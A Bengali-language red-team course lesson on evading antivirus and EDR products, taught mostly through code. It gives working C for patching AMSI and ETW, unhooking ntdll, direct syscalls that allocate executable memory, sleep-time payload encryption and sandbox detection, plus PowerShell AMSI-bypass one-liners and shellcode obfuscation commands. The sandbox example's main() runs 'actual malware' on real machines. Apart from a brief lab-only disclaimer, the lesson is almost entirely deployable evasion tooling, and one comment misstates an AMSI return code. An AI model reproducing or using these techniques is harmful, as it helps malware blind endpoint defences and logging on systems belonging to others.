# ক্লাস ১৫: AV/EDR Evasion — AMSI Bypass, ETW Unhooking, Direct Syscalls, Sleep Encryption 🛡️

> **লেভেল:** Elite | **সময়:** ১০ ঘণ্টা | **পূর্বশর্ত:** Windows internals, C/x64 assembly, Class-14

> ⚠️ **শুধুমাত্র শিক্ষামূলক ও Red Team lab পরিবেশে ব্যবহার করো।**

---

## 🎯 এই ক্লাসে যা শিখব

- Modern AV/EDR কীভাবে detection করে
- AMSI (Antimalware Scan Interface) bypass
- ETW (Event Tracing for Windows) patching
- API unhooking (ntdll restore)
- Direct syscalls (Hell's Gate, Syswhispers2)
- Sleep encryption (payload hiding during sleep)
- Sandbox detection techniques
- Entropy reduction
- Cobalt Strike beacon evasion concepts

---

## 🔍 How AV/EDR Detects Malware

```
Detection Mechanisms:

1. STATIC ANALYSIS (before execution):
   ├── Signature matching (hash/byte patterns)
   ├── YARA rules
   ├── Entropy analysis (high entropy = encrypted/packed)
   ├── PE structure anomalies
   └── String matching

2. DYNAMIC ANALYSIS (during execution):
   ├── API hooking (userland hooks in ntdll.dll)
   ├── AMSI scanning (before ScriptBlock execution)
   ├── ETW (Event Tracing for Windows) telemetry
   ├── Kernel callbacks (process/thread/image load)
   └── Memory scanning (Moneta, BeaconEye)

3. BEHAVIORAL ANALYSIS:
   ├── Process ancestry (who spawned what)
   ├── API call sequences
   ├── Network connections
   └── File/registry operations

Evasion Strategy:
Kill signals 1,2,3 → bypass all 3 layers!
```

---

## 🛡️ AMSI Bypass

```c
// ═══════════════════════════════════════════════
// AMSI = Antimalware Scan Interface
// Called by PowerShell, .NET, VBScript, JScript
// before executing scripts/assemblies
// ═══════════════════════════════════════════════

// ─────────────────────────────────────────────
// Method 1: Patch AmsiScanBuffer() to always return AMSI_RESULT_CLEAN
// ─────────────────────────────────────────────
#include <windows.h>
#include <stdio.h>

// Patch first bytes of AmsiScanBuffer to return immediately:
// mov eax, 0x80070057  (AMSI_RESULT_CLEAN = S_OK or AMSI_RESULT_NOT_DETECTED)
// ret
// → Any scan returns 0 (clean)!

void patch_amsi() {
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) {
        printf("[-] amsi.dll not loaded\n");
        return;
    }

    LPVOID AmsiScanBuffer = GetProcAddress(amsi, "AmsiScanBuffer");
    printf("[*] AmsiScanBuffer: %p\n", AmsiScanBuffer);

    // Patch bytes:
    // xor eax, eax  ; eax = 0 (AMSI_RESULT_CLEAN)
    // ret
    unsigned char patch[] = { 0x31, 0xC0, 0xC3 };  // xor eax,eax; ret

    DWORD old_prot;
    VirtualProtect(AmsiScanBuffer, sizeof(patch), PAGE_EXECUTE_READWRITE, &old_prot);
    memcpy(AmsiScanBuffer, patch, sizeof(patch));
    VirtualProtect(AmsiScanBuffer, sizeof(patch), old_prot, &old_prot);

    printf("[+] AMSI patched!\n");
}

// ─────────────────────────────────────────────
// Method 2: PowerShell AMSI bypass (in-memory)
// ─────────────────────────────────────────────
/*
# PowerShell AMSI bypass (classic, 2019 — many variants exist):
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils') |
    ?{$_} | % {
    $_.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
}

# Or (Matt Graeber's one-liner):
[Runtime.InteropServices.Marshal]::WriteInt32([Ref].Assembly.GetType(
    'System.Management.Automation.AmsiUtils').GetField(
    'amsiSession','NonPublic,Static').GetValue($null),0)

# Modern obfuscated version (bypass string detection):
$a = 'AmsiUtils'; $b = 'amsiInitFailed'
[Ref].Assembly.GetType("System.Management.Automation.$a").
    GetField($b,'NonPublic,Static').SetValue($null,$true)
*/
```

---

## 🪝 ETW Patching

```c
// ═══════════════════════════════════════════════
// ETW = Event Tracing for Windows
// Microsoft Defender for Endpoint uses ETW events
// to detect suspicious behavior (injection, AMSI bypass)
// ═══════════════════════════════════════════════

// ETW events come from: ntdll!EtwEventWrite
// Patch it to prevent telemetry from reaching EDR!

void patch_etw() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    LPVOID EtwEventWrite = GetProcAddress(ntdll, "EtwEventWrite");

    printf("[*] EtwEventWrite: %p\n", EtwEventWrite);

    // Patch: ret (just return immediately without logging):
    unsigned char patch[] = { 0xC3 };  // ret

    DWORD old_prot;
    VirtualProtect(EtwEventWrite, sizeof(patch), PAGE_EXECUTE_READWRITE, &old_prot);
    *(unsigned char *)EtwEventWrite = patch[0];
    VirtualProtect(EtwEventWrite, sizeof(patch), old_prot, &old_prot);

    printf("[+] ETW patched! No more telemetry.\n");
}

// ═══════════════════════════════════════════════
// Combined: Patch AMSI + ETW before executing payload
// ═══════════════════════════════════════════════
int main() {
    patch_amsi();
    patch_etw();
    // Now execute payload with reduced detection risk:
    // ... execute_shellcode() ...
    return 0;
}
```

---

## 🔓 API Unhooking (Restore ntdll from Disk)

```c
// ═══════════════════════════════════════════════
// EDR hooks WinAPI functions in ntdll.dll by:
// 1. Loading ntdll.dll into process
// 2. Placing JMP instructions at start of sensitive APIs
//    (NtCreateProcess, NtAllocateVirtualMemory, etc.)
// 3. JMP redirects to EDR's own DLL for inspection
//
// BYPASS: Load a FRESH copy of ntdll.dll from disk,
// copy original bytes over the hooked ones!
// ═══════════════════════════════════════════════

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

BOOL unhook_ntdll() {
    // Get currently loaded (hooked) ntdll:
    HMODULE hooked_ntdll = GetModuleHandleA("ntdll.dll");
    if (!hooked_ntdll) return FALSE;

    // Load fresh ntdll from disk (not hooked):
    HANDLE hFile = CreateFileA("C:\\Windows\\System32\\ntdll.dll",
        GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    HANDLE hMapping = CreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    LPVOID fresh_ntdll = MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    if (!fresh_ntdll) return FALSE;

    // Parse PE headers to find .text section:
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)fresh_ntdll;
    PIMAGE_NT_HEADERS nt  = (PIMAGE_NT_HEADERS)((BYTE *)fresh_ntdll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++, section++) {
        if (strncmp((char *)section->Name, ".text", 5) == 0) {
            printf("[*] Found .text section at VA: 0x%X, size: 0x%X\n",
                section->VirtualAddress, section->SizeOfRawData);

            // Calculate addresses:
            LPVOID hooked_text  = (BYTE *)hooked_ntdll + section->VirtualAddress;
            LPVOID fresh_text   = (BYTE *)fresh_ntdll  + section->VirtualAddress;
            SIZE_T text_size    = section->SizeOfRawData;

            // Make hooked .text section writable:
            DWORD old_prot;
            if (!VirtualProtect(hooked_text, text_size, PAGE_EXECUTE_READWRITE, &old_prot)) {
                printf("[-] VirtualProtect failed: %lu\n", GetLastError());
                break;
            }

            // Overwrite hooked bytes with clean bytes from disk:
            memcpy(hooked_text, fresh_text, text_size);

            // Restore permissions:
            VirtualProtect(hooked_text, text_size, old_prot, &old_prot);

            printf("[+] ntdll.dll unhooked!\n");
            break;
        }
    }

    UnmapViewOfFile(fresh_ntdll);
    CloseHandle(hMapping);
    CloseHandle(hFile);
    return TRUE;
}
```

---

## 💀 Direct Syscalls (Bypassing Userland Hooks)

```c
// ═══════════════════════════════════════════════
// DIRECT SYSCALLS — bypass ALL userland hooks
// Instead of calling NtAllocateVirtualMemory (which EDR hooks),
// execute the syscall instruction directly!
// ═══════════════════════════════════════════════

// x64 syscall convention (Windows):
// mov r10, rcx     ; copy first arg to r10
// mov eax, SSN    ; System Service Number
// syscall          ; enter kernel
// ret

// SSN for NtAllocateVirtualMemory = 0x18 (Windows 10 21H2)
// SSNs change between Windows versions!

// SysWhispers2/3 generates the stubs automatically:
// github.com/jthuraisamy/SysWhispers2

// Manual stub example (NtAllocateVirtualMemory):
__asm__(
    ".global NtAllocateVirtualMemoryDirect\n"
    "NtAllocateVirtualMemoryDirect:\n"
    "    mov r10, rcx\n"
    "    mov eax, 0x18\n"   // SSN — adjust per Windows version!
    "    syscall\n"
    "    ret\n"
);

// Declaration:
extern NTSTATUS NtAllocateVirtualMemoryDirect(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

// Usage (bypasses ALL userland EDR hooks!):
LPVOID base = NULL;
SIZE_T size = 0x1000;
NTSTATUS status = NtAllocateVirtualMemoryDirect(
    GetCurrentProcess(),
    &base,
    0,
    &size,
    MEM_COMMIT | MEM_RESERVE,
    PAGE_EXECUTE_READWRITE
);

// ═══════════════════════════════════════════════
// SysWhispers2 Usage (automated):
// ═══════════════════════════════════════════════
// python3 syswhispers.py -a x64 -l msvc -o syscalls \
//     --functions NtAllocateVirtualMemory,NtWriteVirtualMemory,NtCreateThreadEx
// → generates syscalls.h + syscalls.asm
// Compile with MASM (/MASM flag in MSVC)
```

---

## 💤 Sleep Encryption (Payload Hiding)

```c
// ═══════════════════════════════════════════════
// SLEEP ENCRYPTION (Ekko technique)
// Problem: EDR scans process memory during sleep looking for
//          beacon patterns (Cobalt Strike, Havoc, etc.)
// Solution: Encrypt payload in memory while sleeping!
// ═══════════════════════════════════════════════

#include <windows.h>
#include <wincrypt.h>
#include <stdio.h>

// Memory region to protect:
LPVOID g_payload_base = NULL;
SIZE_T g_payload_size = 0;
unsigned char g_key[16];  // Random XOR key

void encrypt_payload() {
    unsigned char *mem = (unsigned char *)g_payload_base;
    for (SIZE_T i = 0; i < g_payload_size; i++) {
        mem[i] ^= g_key[i % 16];
    }
}

void decrypt_payload() {
    encrypt_payload();  // XOR is its own inverse!
}

// Obfuscated sleep: encrypt → sleep → decrypt
void obfuscated_sleep(DWORD ms) {
    // 1. Change payload memory to RW (not RX — hides from RX-scanner):
    DWORD old_prot;
    VirtualProtect(g_payload_base, g_payload_size, PAGE_READWRITE, &old_prot);

    // 2. Encrypt payload in memory:
    encrypt_payload();
    printf("[*] Sleeping %lu ms (payload encrypted)\n", ms);

    // 3. Sleep (during this time, EDR scan finds encrypted blob, not beacon):
    Sleep(ms);

    // 4. Decrypt + restore executable permissions:
    decrypt_payload();
    VirtualProtect(g_payload_base, g_payload_size, PAGE_EXECUTE_READ, &old_prot);
    printf("[*] Awake! Payload decrypted.\n");
}

// Initialize:
void init_sleep_encryption(LPVOID base, SIZE_T size) {
    g_payload_base = base;
    g_payload_size = size;
    // Random key:
    HCRYPTPROV hProv;
    CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT);
    CryptGenRandom(hProv, sizeof(g_key), g_key);
    CryptReleaseContext(hProv, 0);
}
```

---

## 🧊 Sandbox Detection

```c
// ═══════════════════════════════════════════════
// SANDBOX DETECTION — don't run in AV sandbox!
// ═══════════════════════════════════════════════
#include <windows.h>
#include <stdio.h>

BOOL is_sandbox() {
    // Check 1: Very low RAM (sandbox VMs often have <2GB):
    MEMORYSTATUSEX memStatus = {0};
    memStatus.dwLength = sizeof(memStatus);
    GlobalMemoryStatusEx(&memStatus);
    if (memStatus.ullTotalPhys < (2ULL * 1024 * 1024 * 1024)) {
        printf("[!] Low RAM: sandbox?\n");
        return TRUE;
    }

    // Check 2: Single CPU (sandbox often has 1 core):
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) {
        printf("[!] Single CPU: sandbox?\n");
        return TRUE;
    }

    // Check 3: Recent uptime (sandboxes start fresh):
    ULONGLONG uptime = GetTickCount64();
    if (uptime < (5 * 60 * 1000)) {  // Less than 5 minutes:
        printf("[!] Low uptime: sandbox?\n");
        return TRUE;
    }

    // Check 4: Known sandbox hostnames:
    char hostname[256];
    DWORD size = sizeof(hostname);
    GetComputerNameA(hostname, &size);
    const char *sandbox_names[] = {
        "SANDBOX", "MALWARE", "VIRUS", "CUCKOO", "VMWARE",
        "VBOX", "ANALYSIS", "SAMPLE", NULL
    };
    for (int i = 0; sandbox_names[i]; i++) {
        if (strstr(hostname, sandbox_names[i])) {
            printf("[!] Sandbox hostname: %s\n", hostname);
            return TRUE;
        }
    }

    // Check 5: No user interaction (sandboxes have no mouse movement):
    LASTINPUTINFO lii = {sizeof(LASTINPUTINFO)};
    GetLastInputInfo(&lii);
    DWORD idle = GetTickCount() - lii.dwTime;
    if (idle > 5 * 60 * 1000) {
        printf("[!] No user input for 5+ min: sandbox?\n");
        return TRUE;
    }

    return FALSE;
}

int main() {
    if (is_sandbox()) {
        printf("[*] Sandbox detected — exiting cleanly\n");
        return 0;
    }
    printf("[+] Real machine confirmed — executing payload\n");
    // ... run actual malware ...
    return 0;
}
```

---

## 📉 Entropy Reduction

```bash
# ══════════════════════════════════════
# High entropy = AV suspects packing/encryption
# Reduce entropy to avoid static detection!
# ══════════════════════════════════════

# Problem: XOR-encrypted shellcode has entropy ~7.99 (max = 8.0)
# Solution: Add low-entropy "filler" data

# Technique 1: Store shellcode in resource section
# (resources are expected to have high entropy — less suspicious)

# Technique 2: Obfuscate with Base64 + Caesar cipher:
python3 -c "
import base64
key = 13
shellcode_b64 = base64.b64encode(open('shellcode.bin','rb').read()).decode()
# Caesar shift:
obfuscated = ''.join(chr(((ord(c) - 32 + key) % 95) + 32) for c in shellcode_b64)
print(obfuscated)
"

# Technique 3: Embed in an image (steganography):
# Least Significant Bit (LSB) hiding
# Script:
python3 steghide.py --embed -cf image.jpg -ef shellcode.bin -p password

# Technique 4: UUID shellcode encoding
# Shellcode bytes → UUIDs → pass UUID array to UuidFromStringA() to decode!
# github.com/boku7/nim-UUID-shellcode-runner

# Technique 5: Check entropy with:
python3 -c "
import math
data = open('payload.exe','rb').read()
freq = [0]*256
for b in data: freq[b]+=1
entropy = -sum((f/len(data))*math.log2(f/len(data)) for f in freq if f)
print(f'Entropy: {entropy:.2f} / 8.0')
"
# < 7.0 = good, > 7.5 = suspicious to AVs
```

---

## ✅ চেকলিস্ট

- [ ] AMSI patch করে PowerShell-এ EICAR test string scan করেছি
- [ ] ETW patching বুঝেছি ও test করেছি
- [ ] ntdll unhooking technique implement করেছি
- [ ] Direct syscall stub লিখেছি (NtAllocateVirtualMemory)
- [ ] Sleep encryption implement করে memory forensics এড়িয়েছি
- [ ] Sandbox detection checks implement করেছি
- [ ] Payload entropy measure করে reduction strategy ভেবেছি
- [ ] SysWhispers2 দিয়ে automatic syscall stubs generate করেছি
